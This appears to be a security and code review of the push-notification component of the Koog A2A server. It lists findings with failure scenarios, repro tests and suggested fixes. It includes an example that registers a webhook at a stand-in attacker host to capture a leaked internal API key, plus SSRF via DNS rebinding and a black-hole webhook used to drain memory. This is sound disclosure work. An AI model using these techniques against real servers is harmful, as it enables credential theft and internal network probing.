# SRV-PUSH: a2a-server push notifications

Commit: d487f7b98. Files (relative to `a2a/`, in `a2a-server/src/commonMain/kotlin/ai/koog/a2a/server/notifications/`):
`PushNotificationConfigStorage.kt`, `InMemoryPushNotificationConfigStorage.kt`, `PushNotificationSender.kt`,
`SimplePushNotificationSender.kt`, `PushNotificationDispatcher.kt`. Tests skimmed: `notifications/*Test.kt`,
`A2AServerPushNotificationsTest.kt`.

Upstream checked: spec `a2aproject/A2A` @ `v1.0.1` (checkout at `v1.0.1-93-g9fff3e0`); Python SDK `a2a-python` @
`28f8a62` (`v1.3.0-19`); TCK `a2a-tck` @ `104a7b4`.

## Summary

The component is small, well layered, and mostly correct. `TaskEventStream` reports every persisted `TaskEvent`
(under the stream lock, non-cancellably) to `PushNotificationDispatcher.enqueue`. The dispatcher keeps one FIFO queue
and one worker per task, reads the configs with the unscoped `getAll(taskId)` at send time, and fans each event out to
all configs at once. The next event of the task waits until every config has finished with the current one. The
`PushNotificationSender` delivers a single `StreamResponse`. The concurrency is sound: the emptiness check and the key
removal happen atomically, the `ATOMIC` start keeps a worker from being lost on a cancelled scope, the drain finishes
before a key is reused, and graceful shutdown waits through `awaitIdle`. Ordering per task and per config holds, and a
slow task never delays other tasks. The payload shape and the auth and token headers match the Python SDK.

The main problems are operational and security hardening, not logic bugs:
1. **01:** the queue has no bound, and every event waits for all configs of its task. One unresponsive webhook (which
   any client can register inline) limits all configs of that task to one event per sender timeout, and memory grows
   without limit.
2. **02:** `SimplePushNotificationSender` inherits every plugin and default of the caller's base `HttpClient`. With a
   shared client, default headers such as API keys go to URLs the client chose (confirmed).
3. **03, 07:** URL screening runs only when a config is saved. The bundled sender swallows every failure, so a decorator
   that adds retries or dispatch-time checks can't see any failure.

## Findings

### SRV-PUSH-01 [Medium] [correctness] Unbounded per-task queue and a per-event barrier across configs: one black-hole webhook throttles the task and grows memory
- Where: `a2a-server/.../notifications/PushNotificationDispatcher.kt:20` (TODO), `:24-28`, `:92-108`, `:131-145`;
  `SimplePushNotificationSender.kt:55` (15 s default timeout).
- Problem: `dispatch` waits for every config before the next event of the task (`coroutineScope { configs.forEach {
  launch { send } } }`), and the queue has no limit. So the slowest config of a task sets the pace for all of its
  configs. `getAll` isn't scoped, so those configs may belong to other callers. Events that arrive faster than that pace
  stay in memory until they are sent. Nothing limits the number of configs per task (neither the server nor
  `InMemoryPushNotificationConfigStorage`), and nothing ever disables a webhook that keeps failing.
- Real risk assessment:
  - Anyone who may call SendMessage on an agent that declares `pushNotifications` can attach an inline config pointing
    to a host that accepts TCP and never answers. With the default sender, each event then takes the full 15 s timeout.
  - A streaming LLM agent that emits about 500 artifact chunks per task leaves a backlog of about 2 h per task. During
    that time the worker coroutine holds every queued `TaskEvent`. These are copies of chunks the task storage has
    already merged.
  - The backlog grows linearly with the number of such tasks. Graceful shutdown waits for it until the grace deadline.
    Every honest config on the same task gets its notifications hours late.
  - The attacker can't grow memory beyond the event volume the agent produces for tasks they can start, so this is
    not unbounded amplification from a single request. It is still a cheap, persistent memory and latency drain.
- For comparison, the Python SDK awaits `asyncio.gather` over the configs inline in the event consumer
  (`src/a2a/server/agent_execution/active_task.py:398-424`, `src/a2a/server/tasks/base_push_notification_sender.py:102-106`).
  There, a slow webhook back-pressures the task itself instead of growing memory. Koog chose isolation and pays for it
  in memory.
- Failure scenario: config `c1` points to a host that black-holes requests. The agent emits 1000 `artifactUpdate`
  events in 20 s. Config `c2` of the same task receives event 2 only after 15 s, and event 1000 after about 4 h. All
  1000 events stay in the task's `ArrayDeque` for that whole time.
- Direction (any of these):
  - one queue per (task, config), so configs don't wait for each other;
  - a per-queue bound with a drop or coalesce policy, logged;
  - a circuit breaker after N consecutive failures (spec §4.3.3 and §13.2: agents "MAY stop attempting delivery after a
    configured number of consecutive failures");
  - an optional limit on configs per task.

  Ordering per config is preserved by the first option, and it is the only guarantee the KDoc promises.
- Confidence: Confirmed for the barrier and the unbounded queue (code read end to end, and
  `PushNotificationDispatcherTest.testEventIsSentToAllConfigsConcurrentlyBeforeNextEvent` asserts the barrier). The
  memory and latency numbers are plausible arithmetic, not measured.

### SRV-PUSH-02 [Medium] [api] `SimplePushNotificationSender` inherits the base client's plugins: default headers and credentials go to client-chosen webhook URLs
- Where: `SimplePushNotificationSender.kt:34`, `:58-64`.
- Problem: `baseHttpClient.config { ... }` copies the whole user configuration of the base client: `defaultRequest`
  headers and base URL, `Auth` providers, `Logging` (which may log headers), redirect settings, and so on. The webhook
  URL is attacker-controlled input. A deployment that passes its application-wide client leaks that client's default
  credentials to any URL a client registers. A `defaultRequest` base URL also makes a relative config `url` (only
  checked for blankness, `A2AServer.kt:1009`) resolve against an internal host. The KDoc ("The HTTP client to derive
  the sender's client from") gives no warning.
- Failure scenario: `base = HttpClient(CIO) { defaultRequest { header("X-Internal-Api-Key", secret) } }` is passed to
  the sender. A client registers `url = https://attacker.example/hook`. The first notification carries
  `X-Internal-Api-Key: secret`.
- Direction: take an `HttpClientEngine`, or a client the sender fully owns, and build a clean client from it. At the
  least, document in the KDoc that all plugins and defaults of the base client apply to webhook requests, and that a
  dedicated client is recommended.
- Confidence: Confirmed by repro `SRV-PUSH-repro-dispatcher-and-sender.kt.txt`, test
  `testBaseClientDefaultHeadersLeakToWebhook`. The header arrives at the webhook. Command:
  `./gradlew :a2a:a2a-server:jvmTest --tests "ai.koog.a2a.server.notifications.SrvPush*"`, passed.
- Note on ownership (checked, not a bug): with a factory-created CIO base client, `sender.close()` does not break the
  base client, because the base client's job keeps the shared engine alive (repro
  `SRV-PUSH-repro-client-ownership.kt.txt`, `testSenderCloseAndBaseClient`: the request after `close()` returned
  `Success(ok)`). The engine is released only once both clients are closed. The KDoc should say that the caller keeps
  ownership of `baseHttpClient`. The SUT (`test-tck/a2a-test-server-tck/.../Main.kt:60`, `:80`) closes only the sender
  and never closes the inline `HttpClient(CIO)`, which is harmless at process exit.

### SRV-PUSH-03 [Low] [spec] URL screening only at save time; no dispatch-time hook in the bundled sender
- Where: `A2AServer.kt:1001-1007` (`validatePushNotificationConfig`, a no-op by default), `SimplePushNotificationSender.kt:32`.
- Problem: SSRF screening is a SHOULD (spec §13.2). Koog offers it only when a config is saved. A host name that
  resolves to a public address at registration can later resolve to `169.254.169.254` or `10.x` (DNS rebinding or
  record changes), and nothing checks it again before the POST. Python offers `push_url_validator` on
  `BasePushNotificationSender`, which runs on every delivery and fails closed
  (`src/a2a/server/tasks/base_push_notification_sender.py:119-132`). It also ships a ready-made policy,
  `validate_push_notification_url` (`src/a2a/utils/push_url_validator.py:38`). Koog ships neither. The only workaround
  is a decorator around the final `SimplePushNotificationSender`.
- Direction: add an optional `urlValidator: suspend (String) -> Boolean` to `SimplePushNotificationSender`, checked
  before each POST (and possibly reused at save time). Alternatively, document the decorator pattern in the
  `validatePushNotificationConfig` KDoc.
- Confidence: Confirmed (code read). The DNS-rebinding risk is general knowledge, not reproduced.

### SRV-PUSH-04 [Low] [correctness] An `Error` from the sender or the storage silently drops the task's remaining queued events
- Where: `PushNotificationDispatcher.kt:122-146`, `:109-119`.
- Problem: `dispatch` catches only `Exception`. A `Throwable` that isn't an `Exception` cancels the sibling sends,
  escapes `drain`, and its `finally` removes the queue. Examples: `NotImplementedError` from a user's `TODO()`, or a
  `StackOverflowError`. All events still queued for that task are lost without a log line from the dispatcher. The
  error itself goes to the scope's `CoroutineExceptionHandler`, which on the JVM by default is the thread's uncaught
  exception handler.
- Failure scenario: three events are queued, and the sender throws `NotImplementedError` on the first one. Events 2 and
  3 are never sent, and `activeWorkers() == 0`.
- Direction: either log and drop deliberately (log how many events were dropped), or keep the worker alive for
  `Error`s other than fatal VM errors. At minimum, mention it in the KDoc ("Failures of [sender] are logged and
  skipped" is only true for `Exception`).
- Confidence: Confirmed by repro `SRV-PUSH-repro-dispatcher-and-sender.kt.txt`,
  `testErrorFromSenderDropsRemainingQueuedEvents` (passed, and the handler printed
  `uncaught: kotlin.NotImplementedError: boom`).

### SRV-PUSH-05 [Low] [architecture] The dispatcher runs even when the agent card doesn't declare `pushNotifications`
- Where: `A2AServer.kt:380-386` passes `pushConfigStorage`/`pushSender` unconditionally; `turn/TurnManager.kt:239-244`.
- Problem: when the capability is `false`, the CRUD methods are rejected (`A2AServer.kt:1083-1093`) and inline configs
  are ignored (`A2AServer.kt:598`). Even so, the dispatcher is created, and every persisted event of every task triggers
  a `configStorage.getAll` read: a database round trip per artifact chunk with a real storage. If the storage is shared
  or pre-populated, notifications are even sent while the card says push is unsupported.
- Direction: construct `TurnManager` with `null` push collaborators unless `agentCard.capabilities.pushNotifications
  == true`. That is the same three-way condition the inline path already uses.
- Confidence: Confirmed (code read).

### SRV-PUSH-06 [Low] [spec] Content type is `application/json`; spec §4.3.3 shows `application/a2a+json`
- Where: `SimplePushNotificationSender.kt:24`, `:85`.
- Problem: spec v1.0.1 §4.3.3 "Request Format" and the §6.6 example use `Content-Type: application/a2a+json`. Python
  posts with httpx `json=`, which sends `application/json` (`base_push_notification_sender.py:168-172`). The TCK webhook
  receiver doesn't check the header (`tck/webhook/server.py:81-90`). The spec shows the header in an example request
  block, without RFC 2119 wording.
- Direction: decide which to follow (see Open questions). If Koog keeps `application/json`, note the deviation in the
  KDoc next to the token remark.
- Confidence: Confirmed (spec, Python, and TCK read).

### SRV-PUSH-07 [Low] [api] The bundled sender swallows every failure, which blocks retrying or circuit-breaking decorators
- Where: `SimplePushNotificationSender.kt:30`, `:90-94`; `PushNotificationDispatcher.kt:134-142`.
- Problem: the sender and the dispatcher each catch and log failures, so the work is duplicated. Worse, the
  composition is broken: retries with backoff are a SHOULD (spec §13.2), Koog doesn't implement them, and the natural
  extension point is a `PushNotificationSender` decorator. But `SimplePushNotificationSender.send` never throws, so a
  wrapper can't tell a 500 or a timeout from success. The same applies to metrics, and to the circuit breaker suggested
  in 01.
- Direction: let `SimplePushNotificationSender` throw (it already sets `expectSuccess = true`), and leave the logging
  to the dispatcher, which already does it.
- Confidence: Confirmed (code read).

### SRV-PUSH-08 [Low] [api] The `PushNotificationSender` contract is underspecified
- Where: `PushNotificationSender.kt:6-24`.
- Problem: the KDoc doesn't tell implementers four things they need to know:
  - (a) the server waits for `send` before the task's next event, so `send` must be time-bounded, and one that hangs
    stalls all configs of the task and a graceful shutdown;
  - (b) exceptions are logged and not retried;
  - (c) `send` is called concurrently for different configs and tasks;
  - (d) only `TaskEvent`s are passed, although the parameter is typed `Event`. Python's `PushNotificationEvent` is
    `Task | TaskStatusUpdateEvent | TaskArtifactUpdateEvent`.
- Direction: add these to the KDoc. Consider typing the parameter `TaskEvent`. The spec payload allows `message`, but
  the server never pushes one (`TurnManager.kt:154-157`).
- Confidence: Confirmed (code read).

### SRV-PUSH-09 [Low] [spec] The in-memory config storage exposes other callers' credentials, unlike Python's default store
- Where: `InMemoryPushNotificationConfigStorage.kt:15`, `:35-47`.
- Problem: the storage ignores the call context, and `InMemoryTaskStorage` makes every task visible to every caller
  (`tasks/InMemoryTaskStorage.kt:26`). As a result, anyone who knows a task id can Get or List every config of that
  task, including other callers' `authentication.credentials` and `token`. Python's `InMemoryPushNotificationConfigStore`
  is scoped by owner by default (`owner_resolver = resolve_user_scope`,
  `src/a2a/server/tasks/inmemory_push_notification_config_store.py:23-72`). Spec §13.1 says push config operations MUST
  verify access, and §13.2 says credentials SHOULD be stored securely. This is documented and consistent with Koog's
  other in-memory storages, but it is the default the SUT and the examples use.
- Direction: optionally scope the in-memory storage by `ServerCallContext.tenant` and an owner key, or document clearly
  that it is for development only.
- Confidence: Confirmed (code read).

### SRV-PUSH-10 [Nit] [correctness] Empty `credentials` or `token` still produce headers
- Where: `SimplePushNotificationSender.kt:73-83`.
- Problem: `credentials = ""` sends `Authorization: Bearer `, and `token = ""` sends an empty
  `X-A2A-Notification-Token`. ProtoJSON clients may send the empty strings explicitly. Python checks truthiness and
  logs a warning for a scheme without credentials (`base_push_notification_sender.py:199-214`).
- Direction: use `takeIf { it.isNotEmpty() }`.
- Confidence: Confirmed (code read).

### SRV-PUSH-11 [Nit] [api] `InMemoryPushNotificationConfigStorage.save` throws `IllegalArgumentException`, but the SPI documents `PushNotificationException`
- Where: `InMemoryPushNotificationConfigStorage.kt:28-29` vs `PushNotificationConfigStorage.kt:31`.
- Problem: this is unreachable from the server, which always sets both ids, but the reference implementation
  contradicts its own SPI.
- Confidence: Confirmed.

### SRV-PUSH-12 [Nit] [simplification] `activeWorkers()` duplicates `workers`
- Where: `PushNotificationDispatcher.kt:53`, `:82`.
- Problem: `workers.value` already holds `queues.size`. `activeWorkers()` is used only by `PushNotificationDispatcherTest`.
- Confidence: Confirmed.

## Interaction points

### SRV-PUSH-IP-01 With: SRV-STREAM / `TaskEventStream`
- Assumption: `onPersisted` is called exactly once per stored `TaskEvent`, in storage order, under the stream lock and
  non-cancellably, and with the event as stored (the new-task `Task` includes the user message). The dispatcher's order
  is enqueue order, so storage order holds only if no two `TaskEventStream`s for the same task are alive at once.
- To check: `TurnManager.acquire` and `release` keep a single stream per task (`registryMutex`, holders count). If a
  second stream could ever exist concurrently, push order could diverge from storage order. Also confirm that
  `appendHistory` (user message) is correctly *not* reported.
- Where: `turn/TaskEventStream.kt:310-317`, `:285-306`; `turn/TurnManager.kt:870-895`; `PushNotificationDispatcher.kt:59-79`.

### SRV-PUSH-IP-02 With: SRV-TURN / `TurnManager` shutdown
- Assumption: the dispatcher's scope is the TurnManager supervisor scope. `shutdown()` cancels it, which drops the
  queues. `shutdownGracefully` waits for `admittedTurns == 0` and then for `awaitIdle()`. A notification queued after
  that (for example by a CancelTask while draining) is dropped.
- To check: no path persists events after `awaitDrained` returns other than CancelTask (documented). Also check that
  `awaitIdle` can't finish early: it can't, because a key exists from `enqueue` until the worker empties the queue.
- Where: `turn/TurnManager.kt:207-209`, `:239-244`, `:790-818`, `:836-840`.

### SRV-PUSH-IP-03 With: SRV-MSG / SRV-API (inline config lifecycle)
- Assumption: the inline config is validated in `A2AServer.resolveInlinePushConfig`. It is saved in `startTurn` after
  admission, under the processor gate and in `NonCancellable`, so the first event is pushed to it. `deleteAll` runs when
  a new-task turn ends and `taskStorage.get(taskId, STATUS_ONLY, ctx)` returns `null`.
- To check: the absence check is scoped by the turn's `ctx`. A storage that hides a created task from its creator would
  delete the creator's configs. The default id equals the task id, so a re-sent inline config replaces the previous
  one, including a config created through CRUD with id = taskId.
- Where: `A2AServer.kt:591-610`; `turn/TurnManager.kt:373-415`, `:448`, `:597`, `:629-639`.

### SRV-PUSH-IP-04 With: SRV-TASKS / `IdGenerator`
- Assumption: `getAll(taskId)` isn't scoped by tenant or owner, so dispatch is correct only if task ids are unique
  across tenants and owners. New-task ids come from the server's `IdGenerator`, and a client can't choose the id of a
  new task.
- To check: no path lets a client create a task with an id it chose, for example a `message.taskId` for a task that
  doesn't exist yet. Also no `TaskStorage` contract allows the same id in two tenants. Otherwise, configs of tenant A
  would receive the events of tenant B's task.
- Where: `PushNotificationConfigStorage.kt:71-77`; task id generation in `A2AServer.onSendMessageCommon`.

### SRV-PUSH-IP-05 With: SRV-API (config retention)
- Assumption: configs are never deleted when a task reaches a terminal state, and Create is allowed on terminal tasks,
  where it can never fire. The spec only requires that configs persist "until task completion or explicit deletion"
  (§3.1.7), so cleanup is optional.
- To check: whether this is intended. The in-memory storage grows forever, just like `InMemoryTaskStorage`.
- Where: `A2AServer.kt:899-919`.

## Comments and KDoc

- `PushNotificationDispatcher.kt:30`: "Failures of [sender] are logged and skipped": true only for `Exception`, see 04.
- `PushNotificationDispatcher.kt:49`: "A key exists if and only if a worker for that task runs": strictly, a key exists
  from the first `enqueue` (before the `launch`) until the worker removes it. Suggest "while a worker is scheduled or
  running".
- `SimplePushNotificationSender.kt:32`: "Doesn't perform any configuration validation": should point to
  `A2AServer.validatePushNotificationConfig` as the place for SSRF checks.
- `SimplePushNotificationSender.kt:34`: the `baseHttpClient` KDoc should state that plugins and defaults are inherited
  (see 02) and that the caller keeps ownership: `close()` doesn't release the engine while the base client is open.
- `SimplePushNotificationSender.kt:47-52`: the `DEFAULT_JSON` setting `ignoreUnknownKeys = true` has no effect for a
  sender that only encodes, so the setting is noise.
- `PushNotificationSender.kt:9-10`: correct, but missing the contract points from 08.

## Tests (brief)

- The dispatcher tests cover ordering, the barrier, isolation between tasks, sender failures (including a stray
  `CancellationException`), deleted configs, worker cleanup, and scope cancellation. Good and concise.
- Gaps: no test for a failing `configStorage.getAll` (`PushNotificationDispatcher.kt:123-129`), and none for an `Error`
  from the sender (04). `awaitIdle` is covered only indirectly by `A2AServerShutdownTest`.
- `A2AServerPushNotificationsTest` (727 lines) is thorough about the inline config lifecycle. Several tests differ only
  in the server configuration (`testInlineConfigIsIgnored{WhenPushNotificationsAreNotSupported,WithoutPushConfigStorage,WithoutPushSender}`)
  and could be one parameterized loop, as `testOperationsFailWhenPushNotificationsAreNotSupported` already is.

## Open questions

1. Retries with exponential backoff (spec §13.2 SHOULD, §4.3.3 MAY) and "MUST attempt delivery at least once for each
   configured webhook" (§4.3.3). Koog drops queued events on `cancel()` and after a failed `getAll`, and never retries.
   Is "no retries" an accepted decision? `plan.md` §4 doesn't list it, only that the push queue stays unbounded (13).
2. Content type: follow spec §4.3.3 (`application/a2a+json`) or Python (`application/json`)? See 06.
3. Should a per-task limit on configs, and a circuit breaker for webhooks that keep failing, be part of resolving the
   decision-13 TODO, or stay with the deployer (custom storage or sender)?

## Repro files

- `SRV-PUSH-repro-dispatcher-and-sender.kt.txt` (commonTest): `testBaseClientDefaultHeadersLeakToWebhook` (02),
  `testErrorFromSenderDropsRemainingQueuedEvents` (04).
- `SRV-PUSH-repro-client-ownership.kt.txt` (jvmTest, CIO client and server): `testSenderCloseAndBaseClient`, which
  shows that closing the sender does not break the base client.
- Command (from the worktree's koog root): `JAVA_HOME=… ./gradlew :a2a:a2a-server:jvmTest --tests
  "ai.koog.a2a.server.notifications.SrvPush*" -Porg.gradle.java.installations.paths=…`. All three passed, with the
  printed outputs quoted above.
